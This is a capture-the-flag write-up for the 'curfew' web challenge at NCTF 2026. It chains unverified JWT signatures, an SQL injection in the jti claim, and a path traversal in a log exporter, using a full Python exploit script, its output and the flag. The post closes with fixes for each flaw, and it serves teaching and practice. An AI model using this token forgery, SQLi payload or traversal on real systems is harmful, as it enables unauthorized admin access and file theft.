---
title: "NCTF 2026: curfew (JWT no-verify + SQLi + LFI)"
description: "A JWT whose signature is never checked, an SQL injection and an LFI, chained to the flag."
date: 2026-11-30 11:30:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (medium, ~91 pts) |
| **Flag** | `NCTF{1496f48591ec307d9ac3c175}` |
| **Solved By** | **5KY11D01** |

---

![curfew: overview](/assets/img/posts/nctf/nctf-curfew-01-brief.svg){: .shadow .rounded-10 }


### curfew write-up

A school portal claims to have "cut" a student's session during an exam, yet the student keeps reconnecting with ever higher privileges. The goal: impersonate the admin while being a plain student, then read the flag file. Three flaws chain together: the JWT signature is not verified, the `jti` claim is injected into raw SQL, and an admin log-export tool is vulnerable to path traversal.

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### Reconnaissance

The login sets a `curfew_session` cookie, a JWT `HEADER.PAYLOAD.SIGNATURE` whose payload is:

```json
{"sub": 123, "jti": "9b1d-...uuid...", "iat": 1731000000}
```

The role (student/admin) is **not** in the token: the server takes `jti`, looks it up in a `sessions` table, and reads the role server-side. Two findings decide the challenge:

1. **The JWT signature is not verified.** The server calls `jwt.decode(token, options={"verify_signature": False}, algorithms=["HS256"])`, so any bogus signature is accepted. Since `algorithms=["HS256"]` is forced, the classic `"alg":"none"` trick is rejected, which is a decoy.
2. **The `jti` is concatenated into raw SQL**, giving an injection: `WHERE sessions.jti = '<jti>' AND sessions.revoked = 0`.

Sending `jti = ' OR '1'='1` returns the first session in the table, which is the admin session created at startup.

#### Exploitation

Forge a JWT with a bogus signature and an injected `jti`, hit `/admin`, then abuse the log-export path traversal:

```python
import requests, json, base64, time, re
B = "https://w3i3bm4e6bzpahhq.t.ctf.tg"

def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(',', ':')).encode()).rstrip(b'=').decode()

def mk(jti, sub=1):
    h = b64({"alg": "HS256", "typ": "JWT"})
    p = b64({"sub": sub, "jti": jti, "iat": int(time.time())})
    return f"{h}.{p}.AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"   # bogus, not verified

def get(path, jti):
    return requests.get(B + path, cookies={"curfew_session": mk(jti)}, timeout=40, allow_redirects=False)

# 1) admin access via SQLi in the jti
r = get("/admin", "' OR '1'='1")
print("[/admin]", r.status_code)                       # 200 -> we are admin
for lk in re.findall(r'/admin/logs/export\?file=[^"\']+', r.text):
    print("link:", lk)

# 2) path traversal / LFI through the log exporter
for f in ["../../../../flag.txt", "/flag.txt", "../app.py"]:
    r = get("/admin/logs/export?file=" + requests.utils.quote(f), "' OR '1'='1")
    fl = re.search(r'NCTF\{[^}]+\}', r.text)
    print(f, "->", r.status_code, fl.group(0) if fl else r.text[:60])
```

Output:

```
[/admin] 200
link: /admin/logs/export?file=platform-2026-10-12.log
../../../../flag.txt -> 200 NCTF{1496f48591ec307d9ac3c175}
/flag.txt -> 200 NCTF{1496f48591ec307d9ac3c175}
../app.py -> 200 import os import sqlite3 import uuid ...
```

`/admin` returns 200 (not 302/403), so we are admin. The exporter reads any file, including `flag.txt` and the source `app.py`. **Flag:** `NCTF{1496f48591ec307d9ac3c175}`

#### The logic and the flaws

A broken trust model, three errors deep. (a) The JWT is decoded without verifying the signature, so the seal is worthless and anyone can forge a token. (b) The role is read from the DB by `jti`, which is injected into raw SQL; `' OR '1'='1` returns the admin session. (c) The admin log exporter takes an unsanitized filename, a path traversal / LFI that reads any file.

#### How to fix every flaw

- **Verify the JWT signature:** `jwt.decode(token, SECRET, algorithms=["HS256"])` without `verify_signature=False`, and reject invalid tokens. Keep the secret long, random, and out of the code.
- **Parameterize SQL:** `cursor.execute("... WHERE jti = ? AND revoked = 0", (jti,))`, and validate that `jti` is a UUID first.
- **Fix the traversal:** allow-list known log names, or `os.path.basename` the input and confirm the resolved `realpath` stays inside the logs folder; block `..`, absolute paths, separators.
- **Defense in depth:** keep the role in a signed/encrypted server session, apply least privilege (the web user cannot read `/flag.txt`), and do not expose source code.


![curfew: exploit run](/assets/img/posts/nctf/nctf-curfew-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
